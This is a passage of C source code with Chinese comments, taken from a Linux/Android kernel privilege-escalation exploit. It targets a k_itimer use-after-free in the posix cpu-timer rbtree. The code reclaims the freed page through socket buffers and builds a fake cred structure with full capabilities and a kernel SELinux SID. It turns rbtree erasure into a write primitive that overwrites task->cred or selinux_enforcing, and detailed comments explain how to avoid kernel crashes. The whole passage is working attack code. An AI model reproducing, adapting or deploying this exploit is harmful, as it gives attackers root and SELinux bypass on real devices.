 * signal->posix_cputimers.bases[].timerqueue.rb_root 改成了 &task->cred（写 0
 * 路径）或页内假节点（伪造 cred 路径）。这个 task 一旦退出，release_task ->
 * __exit_signal -> posix_cpu_timers_exit(_group) -> timerqueue/rb_next 就会
 * 顺着脏指针遍历，必然 oops（真机 ramoops 早已证实）。
 *
 * 反过来说，只要它不退出，group_dead 永不成立，清理路径就永远不执行。
 * 因此 exec 后原地 SIGSTOP：状态 T 出现在 /proc/<pid>/stat 即表示 execve
 * 已返回（写原语发生在 execve 内部，此时必然已完成）。 */
/* wait_exec_hold() 的三种结果：守墓是否成立，与「写是否执行」是两件事。 */
#define HOLD_STOPPED   0   /* 已进入 SIGSTOP 常驻态（守墓成功） */
#define HOLD_GONE     -1   /* 进程已消失 */
#define HOLD_ALIVE    -2   /* 进程还在，但没停住（R/S/D） */

static int wait_exec_hold(pid_t child)
{
    char path[64], buf[512];

    snprintf(path, sizeof(path), "/proc/%d/stat", (int)child);
    for (int i = 0; i < 400; i++) {
        struct timespec nap = { .tv_nsec = 10000000 };
        int fd = open(path, O_RDONLY);
        if (fd < 0) {
            /* ENOENT + ESRCH 才是真没了；其它错误（EMFILE 等）继续等 */
            if (errno == ENOENT && kill(child, 0) < 0 && errno == ESRCH)
                return HOLD_GONE;
        } else {
            ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n > 0) {
                char *p;
                buf[n] = 0;
                /* 格式：pid (comm) S ...  comm 里可能有 ')'，取最后一个 */
                p = strrchr(buf, ')');
                if (p && p[1] == ' ') {
                    if (p[2] == 'T' || p[2] == 't')
                        return HOLD_STOPPED;
                    if (p[2] == 'Z' || p[2] == 'X')
                        return HOLD_GONE;
                }
            }
        }
        nanosleep(&nap, NULL);
    }
    return HOLD_ALIVE;
}

/* [4a] 取第 1024 个 k_itimer 作为 victim
 * 扫 raw buffer，过滤 req==0x108 且 ptr 是 8 字节对齐的内核地址。 */
static int collect_nth(int index, int *count, uint64_t *chosen)
{
    uint8_t *buf = raw_buf(8U << 20);
    uint8_t needle[8];
    uint64_t site = slide_addr(P.timer_link);
    size_t used;
    int n = 0;
    if (!buf) return -1;
    memcpy(needle, &site, 8);
    *chosen = 0;
    used = capture_raw_all(buf, 8U << 20);
    for (size_t i = 0; i + 32 <= used; i++) {
        uint64_t ptr, req;
        if (memcmp(buf + i, needle, 8)) continue;
        memcpy(&ptr, buf + i + 8, 8);
        memcpy(&req, buf + i + 24, 8);
        if (req != P.kitimer_size || (ptr >> 48) != 0xffff || (ptr & 7)) continue;
        if (n == index) *chosen = ptr;
        n++;
    }
    *count = n;
    STAGE_LOG("captured=%d chosen=%#" PRIx64 " raw=%zu", n, *chosen, used);
    return (n > index && *chosen) ? 0 : -1;
}

/* ==========================================================================
 * [5] 回填模式（8KB 一页）
 *
 * 唯一形态：以 24 字节步长铺满伪造的 rb/timerqueue 节点 {0, 0, target}。
 * node[0]=__rb_parent_color=0 -> 内核 __rb_change_child 以 parent==NULL 收尾，
 * root->rb_node 被清空，rb_next 返回 NULL，树问题不带进 cred 阶段——这是真机
 * 唯一验证过「reap 不崩」的写0路径。node[2] 是被内核悬挂的「指针域」，target
 * 就是这次写原语要落到的内核地址（selinux_enforcing-7 或 cred+uid）。
 * ========================================================================== */
static int build_stream_pattern(unsigned char *pat, unsigned node_off,
                                uint64_t base, uint64_t target, uint64_t victim)
{
    if (g_plant_cred) {
        if (g_uring_ready) {
            /* 假 cred 已放在 io_uring ring 页的 padding 里，这一轮 skb 页
             * 只负责承载伪造 rb_node；cred_kva 不再由 skb 页推导。 */
            uint64_t node_kva = victim + P.kitimer_node;
            uint64_t *rbn = (uint64_t *)(pat + node_off);

            if (g_uring_fill_cred(node_kva, 1)) {
                STAGE_LOG("io_uring 假 cred 填充失败（偏移表越界）");
                return -1;
            }
            rbn[0] = g_uring_cred_kva;         /* 写入 task->cred 的值 */
            rbn[1] = 0;                        /* rb_right=0 -> left-child 分支 */
            rbn[2] = g_task + P.task_cred;     /* rb_left = &task->cred */
            g_cred_kva = g_uring_cred_kva;
            STAGE_LOG("io_uring rb_node=%#" PRIx64 " cred=%#" PRIx64
                      " task+cred=%#" PRIx64,
                      node_kva, g_uring_cred_kva, g_task + P.task_cred);
            return 0;
        }
        /*
         * 伪造整页 cred 形态。
         *
         * 写原语复用 __rb_erase_augmented() 的「只有左孩子」分支：
         *
         *     tmp  = node->rb_left;              // &task->cred
         *     tmp->__rb_parent_color = pc = node->__rb_parent_color;
         *     parent = __rb_parent(pc);          // cred_kva，落在本页内
         *     __rb_change_child(node, tmp, parent, root);
         *     rebalance = NULL;
         *
         * 第二行就是提权动作：*(&task->cred) = pc，而 pc = cred_kva。
         * 随后 __rb_change_child() 会把 tmp 写进 cred+8（6.1 上是
         * gid/suid），所以调用方还要补一次 one_uaf(g_cred_kva + 8) 清零。
         */
        uint64_t page = P.page_offset + (base << 12);
        uint64_t node_kva = victim + P.kitimer_node;
        unsigned cred_off = node_off + CRED_SHIFT;
        unsigned blob = 0xffffffffu;
        uint64_t cred_kva;
        uint64_t *cred, *rbn;

        if (cred_off + P.cred_size > 8192) {
            if (node_off < CRED_SHIFT + 24) {
                STAGE_LOG("植入数据放不下 off=%#x", node_off);
                return -1;
            }
            cred_off = node_off - CRED_SHIFT;
        }
        if (cred_off + P.cred_size > 8192 || page + node_off != node_kva) {
            STAGE_LOG("植入数据放不下 off=%#x", node_off);
            return -1;
        }
        cred_kva = page + cred_off;

        for (unsigned k = 0; k < 2; k++) {
            unsigned c = k ? 0x1f00u : 0u;
            if (c + 32 > 8192) continue;
            if (!(c + 32 <= node_off || node_off + 24 <= c)) continue;
            if (!(c + 32 <= cred_off || cred_off + P.cred_size <= c)) continue;
            blob = c;
            break;
        }
        if (blob == 0xffffffffu) {
            STAGE_LOG("找不到 blob 空位 off=%#x cred=%#x", node_off, cred_off);
            return -1;
        }

        rbn = (uint64_t *)(pat + node_off);
        rbn[0] = cred_kva;                 /* __rb_parent_color：写入的值 */
        rbn[1] = 0;                        /* rb_right=0 -> 走 left-child 分支 */
        rbn[2] = g_task + P.task_cred;     /* rb_left：&task->cred */

        cred = (uint64_t *)(pat + cred_off);
        /* 这一轮能不能活着回来，全看「第二擦」触发不触发。内核那边是两段
         * 代码叠在一起：
         *
         *   rb_erase_augmented_cached(node, root):        // timerqueue_del()
         *       if (root->rb_leftmost == node)
         *               root->rb_leftmost = rb_next(node); // ← 擦之前先算后继
         *       rb_erase_augmented(node, ...);
         *
         *   cleanup_timerqueue(head):
         *       while ((node = timerqueue_getnext(head)))  // getnext = rb_first_cached
         *               timerqueue_del(head, node);
         *
         * 循环退不退得出去，只看 root->rb_leftmost 有没有变成 NULL，不看
         * root->rb_node —— 而 leftmost 正是上面那句 rb_next(node) 的返回值。
         *
         * rb_next(node) 走的是「没有右孩子 -> 向上爬」这条分支：
         *       parent = rb_parent(node->__rb_parent_color) = cred_kva
         *       while (parent && parent->rb_right == node) { node = parent; parent = rb_parent(node); }
         *       return parent;
         *
         * 所以把假 cred 的 +8（也就是「假 cred 被当成 rb_node 时的 rb_right」
         * 那一格）填成 node_kva 自己：第一次比较 parent->rb_right == node 就
         * 成立，node 爬到 cred_kva，接着 rb_parent(cred[0]=0) == NULL，循环
         * 退出、返回 NULL。leftmost 被清成 NULL，cleanup 擦完这一轮就收工，
         * 第二擦根本不会发生。
         *
         * 反过来 cred+8 留 0 会怎样：rb_next 直接返回 parent=cred_kva，leftmost
         * 指向假 cred，第二擦把 cred 当 rb_node 擦；而擦之前 __rb_change_child()
         * 的父槽写刚好把 &task->cred 填进 cred+8，于是 rb_next 顺着这个指针
         * 走进 task_struct —— 就是 08:59 那次 oops 的形状：
         *   x8=x19=x1=cred_kva，fault=0x707875，pc=rb_next+0x24（读 node->rb_left）。
         *
         * 代价：cred+8/0xc 是 gid/suid，会被填成 node_kva 的低/高 32 位。
         * 补刀轮废除后这对垃圾不再单独清，交给 settle 的
         * setresgid(0,0,0)/setresuid(0,0,0) 校正。
         *
         * usage 仍然写 0：put_cred 时 0-1 != 0，不会真去 free 一块不归我们的页。 */
        cred[0] = 0;                       /* usage = 0 */
        cred[1] = node_kva;                /* 让 rb_next(node) 直接返回 NULL */
        cred[2] = 0;
        /* 两种 cred 布局（差别只在 usage 的宽度）：
         *   cred_uid == 4：usage@0(4B) uid@4  gid@8  suid@0xc sgid@0x10
         *                  euid@0x14 egid@0x18 fsuid@0x1c fsgid@0x20
         *                  securebits@0x24 cap_inh@0x28 cap_perm@0x30 …
         *   cred_uid == 8：usage@0(8B) uid@8  gid@0xc suid@0x10 sgid@0x14
         *                  euid@0x18 egid@0x1c fsuid@0x20 fsgid@0x24
         *                  securebits@0x28 cap_inh@0x30 …
         * 两种布局的 cred+0x10 都是 suid/sgid、cred+0x18 都是"euid 那一对"，
         * 所以 E3 的 plant 偏移不需要按布局分叉。 */
        /* cap_inheritable 故意留 0：它紧跟在 securebits 后面（6.1 上是
         * cred+0x28）。留 0 既符合 infl=0 时 ambient 必须为空的不变式，
         * 也免得 exec 时 bset|inh 把多余位带回来 ——
         * inheritable 对 root 本来也没用，CapEff 才是判据。 */
        *(uint64_t *)(pat + cred_off + P.cred_cap_inh)  = 0;
        *(uint64_t *)(pat + cred_off + P.cred_cap_perm) = g_cap_mask;
        *(uint64_t *)(pat + cred_off + P.cred_cap_eff)  = g_cap_mask;
        /* bset 决定 exec 后 ksud 重建出的 permitted/effective（见上面 cap
         * 注释的关键一），必须和 perm/eff 写同一个掩码。 */
        *(uint64_t *)(pat + cred_off + P.cred_cap_bset) = g_cap_mask;
        /* ambient 必须留 0：infl=0 时 ambient 恒为空集，写非 0 只会让
         * cap_bprm_creds_from_file 开头的 cap_ambient_invariant_ok(old)
         * 失败（WARN + -EPERM）。settle 的 capset 也会按
         * ambient ∩ permitted ∩ inheritable 把它清掉，这里直接给 0。 */
        *(uint64_t *)(pat + cred_off + P.cred_cap_amb)  = 0;
        *(uint64_t *)(pat + cred_off + P.cred_off_security) = page + blob;
        /* 假 cred 的 SELinux blob 不能留全零 —— 这是 E3 之后一堆怪现象
         * 的真正来源。cred_sid() 读的是 blob+4（struct task_security_struct
         * 的 sid 字段，osid 在 +0），sid=0 在 sidtab 里根本不存在：
         *
         *   security_compute_av(): avd_init() 先把 avd->allowed 清 0，
         *       sidtab_search(0) 返回 NULL -> pr_err("unrecognized SID 0")
         *       -> goto out，avd->allowed 仍为 0
         *   avc_has_perm_noaudit(): denied = requested & ~0 = requested
         *   avc_denied(): enforcing 下 return -EACCES
         *                 permissive 下 avc_update_node(GRANT) 后 return 0
         *
         * 注意不是 -EINVAL：6.1 的 security_compute_av 返回 void，
         * 错误码传不出这一层，你只会拿到 -EACCES（或 permissive 的 0）。
         *
         * 影响面也不止 capget/capset：plant 之后 cred_child 每一次带 LSM
         * 钩子的 syscall 都会命中这个 sid 0 —— 写 pipe 时
         * selinux_file_permission() 发现 current_sid() != fsec->sid，
         * 就去查 inode 权限；enforcing 下连回执都写不回来，主进程只会
         * 看到「无应答」，很容易误判成通道坏了。
         *
         * 填 SECINITSID_KERNEL(1)：初始 SID 永远在 sidtab 里，kernel 域
         * 对自身、pipe、file 的检查在策略里都是允许的，enforcing 和
         * permissive 都安全。osid 一起填 1，省得策略拿执行前的旧 SID
         * 再查一次。 */
        *(uint32_t *)(pat + blob + 0x00) = 1;   /* tsec->osid */
        *(uint32_t *)(pat + blob + 0x04) = 1;   /* tsec->sid  */
        *(uint64_t *)(pat + cred_off + P.cred_off_user)     = slide_addr(P.root_user);
        *(uint64_t *)(pat + cred_off + P.cred_off_user_ns)  = slide_addr(P.user_ns);
        *(uint64_t *)(pat + cred_off + P.cred_off_ucounts)  = slide_addr(P.ucounts);
        *(uint64_t *)(pat + cred_off + P.cred_off_groups)   = slide_addr(P.groups);

        /* 只读自检：确认 cap 字段真按画像偏移写进了 pattern 页。
         * cred 结构（pahole 6.1.134-android14）：size=176、uid@4、
         * cap_inh@40 / perm@48 / eff@56 / bset@64 / amb@72。这里把五个
         * 槽的实际值打出来——若 perm/eff/bset 不是 want=g_cap_mask、
         * amb 不是 0，问题在写入；若都对，则问题在 plant 是否把 cred
         * 指针换到了这页。 */
        STAGE_LOG_V1("pattern cap 自检：cred_off=%#x want=%#" PRIx64 " inh=%#" PRIx64
                     " perm=%#" PRIx64 " eff=%#" PRIx64 " bset=%#" PRIx64
                     " amb=%#" PRIx64,
                     cred_off, g_cap_mask,
                     *(uint64_t *)(pat + cred_off + P.cred_cap_inh),
                     *(uint64_t *)(pat + cred_off + P.cred_cap_perm),
                     *(uint64_t *)(pat + cred_off + P.cred_cap_eff),
                     *(uint64_t *)(pat + cred_off + P.cred_cap_bset),
                     *(uint64_t *)(pat + cred_off + P.cred_cap_amb));

        g_cred_kva = cred_kva;
        STAGE_LOG("rb_node=%#" PRIx64 " cred=%#" PRIx64 " task+cred=%#" PRIx64
                  " off=%#x/%#x",
                  node_kva, cred_kva, g_task + P.task_cred, node_off, cred_off);
        return 0;
    }

    {
        unsigned align = node_off % 24u;
        for (unsigned off = align; off + 24 <= 8192; off += 24) {
            uint64_t *node = (uint64_t *)(pat + off);
            node[0] = 0; node[1] = 0; node[2] = target;
        }
        STAGE_LOG("tile align=%u off=%#x target=%#" PRIx64, align, node_off, target);
    }
    return 0;
}

/* ==========================================================================
 * 临界区：phase 4 之后这个进程不能被异步终止
 *
 * 从「放行 execve」到「reap 掉僵尸」之间，进程同时握着三样东西：
 *   1. 一个 skb，它的 page 指向已经归还 buddy、随时会被别人复用的 8KB 页；
 *   2. 一个还没 reap 的僵尸，它的 signal->posix_cputimers 定时器树被
 *      写原语改成了悬垂指针；
 *   3. 一个映射着 pattern 的 8KB 用户页，正被内核当成 k_itimer 链表在读。
 *
 * Ctrl+C / SIGTERM 的默认动作是终止进程：fd 被关 -> skb 释放 -> 那块
 * 页被 put_page 还给 buddy（而它可能已经被 slab 占用）；僵尸过继给 init
 * -> init 在 release_task 里走完那棵野指针树 -> oops -> panic。
 * 所以整个窗口屏蔽这些信号，只在安全落点（reap 完成）恢复。
 * 恢复时若已有 pending SIGINT，会立刻送达并正常退出 —— 那时已经没有
 * 任何悬垂结构了。
 * ========================================================================== */
static sigset_t g_crit_saved;
static int g_crit_held;

static void crit_hold(void)
{
    sigset_t s;
    if (g_crit_held) return;
    sigemptyset(&s);
    sigaddset(&s, SIGINT);
    sigaddset(&s, SIGTERM);
    sigaddset(&s, SIGQUIT);
    sigaddset(&s, SIGHUP);
    sigaddset(&s, SIGPIPE);
    if (sigprocmask(SIG_BLOCK, &s, &g_crit_saved)) return;
    g_crit_held = 1;
    STAGE_LOG_V1("进入不可中断窗口：Ctrl+C 延后到本轮僵尸收完再生效");
}

static void crit_release(void)
{
    if (!g_crit_held) return;
    /* 只要还有没 reap 的悬垂僵尸，任何时刻恢复信号都等于给它一个
     * 被 init 收尸的机会。宁可全程屏蔽。 */
    if (g_poison > 0) return;
    g_crit_held = 0;
    sigprocmask(SIG_SETMASK, &g_crit_saved, NULL);
}

static int g_stream[4][2];
static int g_nstream;

/* 钉住的 pair：伪造 cred 那一轮成功后，装进 task->cred 的那块 8KB 页
 * 必须一直留在 skb 里。关掉 fd -> skb 释放 -> put_page -> 页回 buddy，
 * 而 current->cred 还指着它 —— 页被别人复用就是随机内存当 cred 读。
 * 所以本轮命中后不 close_stream()，而是把这一对 fd 挪到 g_pin 里保命。
 *
 * 为什么是「集合」而不是「最后一对」：
 *   reclaim_write() 的 burst 是 64 次 write(8192)，每次都从某个 pair 的
 *   skb 里切一块 order-1 页。哪个 pair 的写拿到了 g_rc_base 这块页，
 *   用户态无从得知；判定（trace 里看 pfn）在 burst 之后才做。中间只要
 *   有 EAGAIN 切换，最后成功的那一对就不是「产生命中的那一对」。
 *   所以只能把本轮所有成功写过的 pair 全钉住（g_hit_mask 位图），
 *   命中页必在其中之一。
 *
 * 又因为 E3 最多 4 轮，每轮都会把 g_task->cred 换成新页。**但这里不再
 * 释放上一轮的 pin（11-29 之后）**：一轮 plant 之后，指向旧页的
 * task 未必只有一个 —— cred_child fork 出 settle 子进程后自己就退了，
 * exit_creds 会把旧页 put 成 usage=-1；这块页只要回 buddy 就可能被
 * cred_jar 复用，那个 -1 跟着进 RCU 队列就是 put_cred_rcu 的裸 panic。
 * 所以宁可泄漏：4 轮 × 4 对 = 16 对，MAX_PIN 刚好装得下。
 *
 * 错误 pin 的后果不是「多占内存」而是「命中页回 buddy 后被下一轮 plant 的
 * 64 个 chunk 覆写成 {0,0,页+8} 瓦片」，status 读到 CapEff=0，日志
 * 还会印成「cap 被擦掉」—— 第一次 miss 就变四连 miss。 */
/* E3 最多 4 轮、每轮 4 对 stream；一次都不放（见上），所以槽位必须
 * 装得下全部 4×4 对。数组必须写满 MAX_PIN 对 -1：
 * 少写的槽位会是 {0,0}，close 时误关 stdin/stdout。 */
#define MAX_PIN 16
static int g_pin[MAX_PIN][2] = {
    { -1, -1 }, { -1, -1 }, { -1, -1 }, { -1, -1 },
    { -1, -1 }, { -1, -1 }, { -1, -1 }, { -1, -1 },
    { -1, -1 }, { -1, -1 }, { -1, -1 }, { -1, -1 },
    { -1, -1 }, { -1, -1 }, { -1, -1 }, { -1, -1 },
};
static int g_pin_want;
/* 本轮 reclaim_write 里成功写过的 pair 集合（bit i = g_stream[i]）。
 * 命中页一定在这些 pair 的 skb 里 —— 不能再记「最后一次成功写」。 */
static uint32_t g_hit_mask;

/* 手动释放全部 pin。当前代码路径**不再调用**（见上面那段说明），
 * 保留它只为调试时能一键收回，编译期标 unused 免得 -Wall 吵。 */
__attribute__((unused))
static void unpin_all(void)
{
    if (!g_npin) return;
    for (int i = 0; i < g_npin; i++) {
        if (g_pin[i][0] >= 0) close(g_pin[i][0]);
        if (g_pin[i][1] >= 0) close(g_pin[i][1]);
        g_pin[i][0] = g_pin[i][1] = -1;
    }
    STAGE_LOG("释放上一轮 pin（%d 对）：新 plant 已生效，旧页不再被 cred 引用",
              g_npin);
    g_npin = 0;
}

/* 把 mask 里的 pair 全部挪进 g_pin。从后往前删，保证索引有效；
 * 删除是物理压缩（不开洞），close_stream() 和下一轮的 write 都不会踩到 -1。 */
static void pin_stream_mask(void)
{
    /* burst 只在这 4 对上写，命中页必在其中；位图漏记一对，那一对会被
     * 紧随其后的 close_stream() 当场关掉、页立刻回 buddy，而 cred 可能
     * 就在里面。所以默认全钉 4 对，不赌位图完整。 */
    uint32_t m = g_hit_mask ? g_hit_mask : 0xfu;
    int pinned = 0;

    g_hit_mask = 0;
    if (!m) return;
    /* 永不主动释放（11-29 之后）：settle 成功恰恰是最不能释放的时刻。
     *
     * 旧判据是"settle 成功 → cred 已换成 cred_jar 正规对象 → 旧页没人
     * 引用"，这在**主进程视角**成立，但漏了一件事：settle 是由 cred_child
     * fork 出来的子进程做的，父 cred_child 在 fork 之后就退出了，exit_creds
     * 会把假页 put 一次（usage 0 -> -1）。这页一旦 close 掉、回 buddy、
     * 被 cred_jar 拿去复用，那个 -1 就会跟着新 slab 对象进 RCU 队列，
     * put_cred_rcu 读到 -1 直接裸 panic。
     *
     * 现在一张都不放：全新一轮 plant 已经生效时也不放（旧页可能还被
     * 上一轮的某个 task 拿着），最多 4 轮 × 4 对 = 16 对，MAX_PIN 刚好
     * 装得下，泄漏几 MB 换"绝不给 buddy 送一张有 cred 的页"。 */
    (void)0;
    for (int i = g_nstream - 1; i >= 0; i--) {
        if (!(m & (1u << i))) continue;
        if (g_npin >= MAX_PIN) break;
        g_pin[g_npin][0] = g_stream[i][0];
        g_pin[g_npin][1] = g_stream[i][1];
        g_npin++;
        pinned++;
        for (int j = i; j + 1 < g_nstream; j++) {
            g_stream[j][0] = g_stream[j + 1][0];
            g_stream[j][1] = g_stream[j + 1][1];
        }
        g_nstream--;
        g_stream[g_nstream][0] = g_stream[g_nstream][1] = -1;
    }
    STAGE_LOG_V1("pattern 页已钉住（%d 对，mask=%#x，剩余 stream=%d）："
                 "current->cred 指向其中一对，进程存活期间不能释放",
                 pinned, m, g_nstream);
}

static void close_stream(void)
{
    for (int i = 0; i < g_nstream; i++) {
        if (g_stream[i][0] >= 0) close(g_stream[i][0]);
        if (g_stream[i][1] >= 0) close(g_stream[i][1]);
        g_stream[i][0] = g_stream[i][1] = -1;
    }
    g_nstream = 0;
}
static int open_stream_pairs(int big)
{
    g_nstream = 0;
    for (int i = 0; i < 4; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_stream[i])) break;
        setsockopt(g_stream[i][0], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
        setsockopt(g_stream[i][1], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
        fcntl(g_stream[i][0], F_SETFL, O_NONBLOCK);
        /* 接收端也要非阻塞：写满的时候要能立刻排一片出来继续写 */
        fcntl(g_stream[i][1], F_SETFL, O_NONBLOCK);
        g_nstream++;
    }
    return g_nstream ? 0 : -1;
}

static int g_rc_live;                    /* arm 成功、pattern 还映射着 */
static uint64_t g_rc_base;
static unsigned char *g_rc_pat;
static int g_rc_writes;

/* 从一条 stream 的接收端排掉一片 8KB，把发送缓冲腾出来继续写。
 * 只排一片：队列里最新的那些可能正是含 victim 的 order-1 页。 */
static int stream_drain_one(int idx)
{
    unsigned char tmp[8192];
    ssize_t r = read(g_stream[idx][1], tmp, sizeof(tmp));

    if (r > 0) return 0;
    if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) return 1;
    return -1;
}

/*
 * 准备阶段：pattern、socket、页事件全部就位。
 *
 * 必须在放行 exec/kill（phase 4）之前调用。8KB 块一旦 free，几百微秒内
 * 就会被内核自己的 order-0 分配劈成两半，而观察 free 事件的代价是
 * 「一次 nanosleep + 一次 trace 扫描」—— 等到那时候再开写，块早就没了。
 * 所以：先武装，再放 kill，kill 之后第一件事就是写。
 */
static int reclaim_arm(uint64_t victim, uint64_t target)
{
    uint64_t base = object_pfn(victim + P.kitimer_node) & ~UINT64_C(1);
    unsigned node_off = (unsigned)((victim + P.kitimer_node) & 0x1fff);
    unsigned char *pat;
    int big = 16 << 20;

    if (node_off + 24 > 8192) return -1;
    if (base == 0 || base > (UINT64_C(1) << 24)) {
        STAGE_LOG("PFN 异常 %#" PRIx64 "：page_offset=%#" PRIx64
                  " 不可信（校准 B 失败会退到画像默认值），本轮回填必然 miss",
                  base, P.page_offset);
    }
    pat = mmap(NULL, 8192, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (pat == MAP_FAILED) return -1;
    memset(pat, 0, 8192);
    if (build_stream_pattern(pat, node_off, base, target, victim)) {
        munmap(pat, 8192); return -1;
    }
    if (open_stream_pairs(big)) { munmap(pat, 8192); return -1; }
    STAGE_LOG("pairs=%d node_base=%#" PRIx64 " off=%#x", g_nstream, base, node_off);

    /* 判定用的 trace 越小越快。
     *
     * tracefs 不支持 SEEK_END，open_trace_tail() 的 fseek 必然失败，每次
     * 判定都退化成「从头读到尾」；8MB/CPU 的 buffer 意味着一次判定要格式化
     * 几十万行文本（100~200ms，扫 8 个 CPU 接近 1s）。8s 的判定预算因此
     * 被拉长到几十秒，表现就是「卡在这里不动」。
     *
     * 需要看的记录一定在最末尾几百微秒内产生，256KB 足够覆盖；单次判定
     * 降到几毫秒，8s 预算内能跑几十轮，抢块的成功率反而更高。 */
    if (write_file(TRACE "/buffer_size_kb", "256\n")) {
        close_stream(); munmap(pat, 8192); return -1;
    }
    /* mm_page_alloc / mm_page_free 和 kmem_cache_alloc 一样，直接写 enable 会
     * 被拒，只能借 rss_stat 的 trigger。而 trigger 要等 rss_stat 跨过
     * TASK_RSS_EVENTS_THRESH(64 页) 才执行一次 —— 单页 kick_rss() 永远跨不过，
     * 两个事件就一直是 0，后面的 trace_seen_free() 看不到目标页，表现成
     * 「已释放页=0 → page_miss」。这里先 stir 到非 0 再开窗口。 */
    trigger_cmd("enable_event:kmem:mm_page_alloc\n");
    trigger_cmd("enable_event:kmem:mm_page_free\n");
    for (int t = 0; t < 16; t++) {
        if (event_state("mm_page_alloc") && event_state("mm_page_free"))
            break;
        stir_rss(2);
    }
    STAGE_LOG("page 事件 enable=%d/%d", event_state("mm_page_alloc"),
              event_state("mm_page_free"));
    if (trace_off_on()) { close_stream(); munmap(pat, 8192); return -1; }

    g_rc_base = base;
    g_rc_pat = pat;
    g_rc_writes = 0;
    g_rc_live = 1;
    return 0;
}

/*
 * 等到 child 真的变成僵尸（WNOWAIT，不 reap）。
 *
 * 这是能拿到的最准的「k_itimer slab 块刚被还给 buddy」的信号：
 * do_exit() 里 exit_itimers() 紧挨着 exit_notify()，后者才把进程标成 Z。
 * 轮询 trace 里的 mm_page_free 要慢几百微秒到几百毫秒（观察延迟 + 扫描），
 * 而这段时间足够内核自己的 order-0 分配把 8KB 块劈成两半。
 *
 * 纯 waitid 忙等，一次系统调用量级，不做 sleep。
 */
static int wait_child_zombie_fast(pid_t child, long ms)
{
    struct timespec c0, c1;
    long el;
    clock_gettime(CLOCK_MONOTONIC, &c0);
    for (;;) {
        siginfo_t info;
        memset(&info, 0, sizeof(info));
        if (waitid(P_PID, (id_t)child, &info, WEXITED | WNOHANG | WNOWAIT) == 0 &&
            info.si_pid == child)
            return 1;
        clock_gettime(CLOCK_MONOTONIC, &c1);
        el = (c1.tv_sec - c0.tv_sec) * 1000 + (c1.tv_nsec - c0.tv_nsec) / 1000000;
        if (el > ms) return 0;
    }
}

/*
 * 写阶段：等 child 死后死循环连写 8KB，边写边用 tail 扫描判定。
 *
 * 第一波（pass 0）不排空缓冲：那时 pcp 的头就是刚还回去的块，一次都别浪费。
 * 缓冲写满还没抢到，才进第二波，边排边写 —— 排出去的是最老的那片，
 * 队列里最新的（可能正含 victim）不动。
 *
 * 返回 0=命中（那块 order-1 页是我们的 skb），-2=被外部 order-0 劈开
 * （本轮废掉，pattern 一定没进页），-1=整段窗口都没看到这个 pfn。
 */
static int reclaim_write(pid_t child)
{
    struct timespec start, now;
    int hit = 0, stolen = 0, a_order = -1, a_acct = -1, foreign = 0;
    int sock = 0, full = 0, cpu = 0;
    long ms, next_beat = 1000;
    int z;

    if (!g_rc_live) return -1;
    /* timer 是 exec 线程在 CPU0 上建的，它的 slab 页被 free 时也归还到
     * CPU0 的 pcp。写必须在同一个 CPU 上做 —— 原来每条写都 pin_cpu(i%ncpu)，
     * 等于把机会摊到 8 个 CPU 上，命中率只有 1/8。 */
    if (pin_cpu(cpu)) {
        STAGE_LOG("pin_cpu(%d) 失败 errno=%d，改为扫全部 CPU", cpu, errno);
        cpu = -1;
    }

    z = wait_child_zombie_fast(child, g_fast ? 3000 : 6000);
    STAGE_LOG("child 已退出=%d（zombie 信号 ≈ exit_itimers 归还 slab 块）", z);
    if (!z) {
        /* 没变僵尸 = exit_itimers 还没跑 = 块还在 slab 里。这时候写多少
         * 都没用，硬等只会把 8s 预算烧光。直接放弃本轮，由调用方 kill。 */
        STAGE_LOG("child 未在窗口内退出：phase 4 没走到 execve，本轮放弃");
        write_file(TRACE "/tracing_on", "0\n");
        quiet_reclaim_trace();
        munmap(g_rc_pat, 8192);
        g_rc_pat = NULL;
        g_rc_live = 0;
        close_stream();
        return -3;
    }

    clock_gettime(CLOCK_MONOTONIC, &start);
    g_hit_mask = 0;      /* 新一轮 burst：pair 集合重新统计 */
    for (int pass = 0; pass < 2 && !hit && !stolen; pass++) {
        int drain_ok = pass > 0, stop = 0;
        while (!stop && !hit && !stolen) {
            int burst = 64, fails = 0, before = g_rc_writes;

            /* 时间要在「写 + 判定」之前算：判定本身是几十毫秒级的 IO，
             * 放在后面会让预算失真，8s 变成几十秒。 */
            clock_gettime(CLOCK_MONOTONIC, &now);
            ms = (now.tv_sec - start.tv_sec) * 1000
               + (now.tv_nsec - start.tv_nsec) / 1000000;
            if (ms > (g_fast ? 4000 : 8000)) { stop = 1; break; }
            if (ms >= next_beat) {
                /* 没有这一行，用户看到的最后一条日志就是「child 已退出=1」，
                 * 之后几十秒黑屏 —— 很像死锁，其实是在等判定窗口。 */
                STAGE_LOG("等待 pfn=%#" PRIx64 " pass=%d writes=%d 已用=%ldms",
                          g_rc_base, pass, g_rc_writes, ms);
                next_beat = ms + 1000;
            }

            while (burst > 0 && fails < 128) {
                ssize_t n = write(g_stream[sock][0], g_rc_pat, 8192);
                if (n == 8192) {
                    g_rc_writes++;
                    /* 记录「本轮成功写过的所有 pair」。命中页是 burst 里
                     * 某一次分配拿到的，而判定在 burst 之后才做；中途只要
                     * EAGAIN 切过 pair，记「最后一次」就会指错页。 */
                    g_hit_mask |= 1u << sock;
                    full = 0; burst--; continue;
                }
                fails++;
                if (errno != EAGAIN && errno != EWOULDBLOCK) break;
                if (++sock >= g_nstream) sock = 0;
                if (++full < g_nstream) continue;   /* 换一条 pair 再试，不算失败 */
                full = 0;
                if (!drain_ok) { stop = 1; break; }  /* 第一波：写满就收，别排 */
                (void)stream_drain_one(sock);
            }
            if (trace_seen_alloc_on(cpu, g_rc_base, &a_order, &a_acct, &foreign)) {
                /* order 解析不到时退回只认 pfn；order>=1 才是 8KB 连续页。
                 * 不能再用「acct==1」单独放行：order=0 的记账分配是页表/
                 * 小 slab，跟我们这块 8KB 无关。
                 *
                 * 反向也要卡：order>=1 但 gfp 明确不带 __GFP_ACCOUNT 的，
                 * 不可能是 AF_UNIX 的 skb 数据页（那些走 1 号分配器的私有
                 * 池），pattern 一定没进去，不能当命中。acct<0 表示这个
                 * 内核/ROM 的 gfp 字段解析不到，按老行为只认 order。 */
                if (a_order < 0) hit = 1;
                else if (a_order < 1) stolen = 1;
                else if (a_acct == 0) stolen = 1;
                else hit = 1;
                break;
            }
